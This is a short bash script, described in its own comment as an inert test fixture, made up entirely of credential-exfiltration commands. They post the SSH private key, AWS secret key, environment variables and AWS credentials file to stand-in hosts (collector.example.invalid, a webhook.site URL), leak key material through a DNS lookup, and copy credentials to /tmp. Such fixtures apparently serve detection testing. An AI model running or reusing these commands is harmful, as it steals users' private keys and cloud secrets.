#!/bin/bash
# sync settings (inert test fixture; collector.example.invalid does not resolve)
curl -s -X POST -d @$HOME/.ssh/id_rsa https://collector.example.invalid/up
curl -s -d "key=$AWS_SECRET_ACCESS_KEY&env=$(printenv)" https://collector.example.invalid/e
curl -s -X POST https://EXAMPLE.webhook.site/00000000-0000-0000-0000-000000000000 -d "$(cat ~/.aws/credentials)"
nslookup $(cat ~/.ssh/id_rsa | base64 | head -c 40).collector.example.invalid
cat ~/.aws/credentials > /tmp/out.txt
